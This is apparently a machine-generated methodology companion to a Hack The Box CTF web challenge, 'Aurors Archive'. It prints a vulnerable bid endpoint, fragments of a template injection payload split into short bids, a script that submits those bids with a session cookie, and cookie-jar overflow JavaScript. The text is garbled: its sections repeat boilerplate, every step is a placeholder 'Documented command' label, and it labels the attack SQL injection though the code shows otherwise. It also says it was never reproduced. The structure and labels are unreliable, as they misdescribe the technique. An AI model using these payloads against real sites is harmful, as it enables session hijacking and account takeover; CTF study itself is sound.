# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-118EA61E80CDC536`
> Repository: hackthebox/cyber-apocalypse-2025
> Original path: web/web_aurorus_archive/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/web/web_aurorus_archive/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Cyber Apocalypse 2025
**Difficulty:** 

## Description

Aurors Archive 09th March 2025 ​Prepared By: Xclow3n ​Challenge Author(s): Xclow3n ​Difficulty: Hard ​Classification: Official

## Concept

Aurors Archive 09th March 2025 ​Prepared By: Xclow3n ​Challenge Author(s): Xclow3n ​Difficulty: Hard ​Classification: Official

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

wget, python

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** {% extends "layout.html" %}

{% block content %}

  
    
    My Bids
  
  {% if bids and bids.length > 0 %}
    
      
        
          Resource Name
          Bidder
          Bid Amount
          Placed On
        
      
      

        {% for bid in bids %}
        
          {{ bid.resourcename }}
          {{ bid.bidder }}
          {{ bid.amount }}
          {{ bid.createdat }}
        
        {% endfor %}
      
    
  {% else %}
    You have not placed any bids yet.
  {% endif %}

{% endblock %}

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```javascript
function initMyBidsVue() {
  new Vue({
    el: "#my_bids",
    delimiters: ['${', '}'],
    data: {
    },
    computed: {
    },
    methods: {
    }
  });
}
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```javascript
router.post('/auctions/:id/bids', isAuthenticated, async (req, res) => {
  try {
    const auctionId = req.params.id;
    const userId = req.session.userId;
    const { bid } = req.body;

    if (bid.length > 10) {
      return res.status(400).json({ success: false, message: 'Too long' });
    }
    await placeBid(auctionId, userId, bid);
    return res.json({ success: true });
  } catch (err) {
    console.error('Error placing bid:', err);
    const status = err.message.includes('Invalid') ? 400
                  : (err.message.includes('not found') || err.message.includes('closed')) ? 404
                  : 500;
    return res.status(status).json({ success: false, message: err.message || 'Internal server error.' });
  }
});
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
...SNIP...
${`[z]}
${a+=`}
${ohhh}
${`[z]}
${a+=`}
${nhhh}
${`[z]}
${a+=`}
${shhh}
${`[z]}
${a+=`}
...SNIP...

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```python
import requests

url = "http://{target_ip}:32025/api/auctions/1/bids"
headers = {
    "Content-Type": "application/json",
    "Accept": "application/json, text/plain, */*",
    "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{target_ip} Safari/537.36",
    "Cookie": "connect.sid=[SESSION COOKIE]"
}

with open("words.txt") as f:
    for line in f:
        bid_value = line.strip()
        if not bid_value:
            continue
        data = {"bid": bid_value}
        r = requests.post(url, json=data, headers=headers)
        print(f"Sent bid '{bid_value}' -> Status: {r.status_code}")
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```javascript
for (let i = 0; i < 300;i++){
    document.cookie = "cookie"+i+"=a; Secure"
}

for (let i = 0; i < 300;i++){
    document.cookie = "cookie" + i + "=a; expires=Thu, 01 Jan 1970 00:00:01 GMT";
}
```

## Source

- Repository: `hackthebox/cyber-apocalypse-2025`
- Path: `web/web_aurorus_archive/README.md`
- Commit: `843bdcc55112c5b68b05b5fe706fbbb1dad9b551`
- URL: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/web/web_aurorus_archive/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
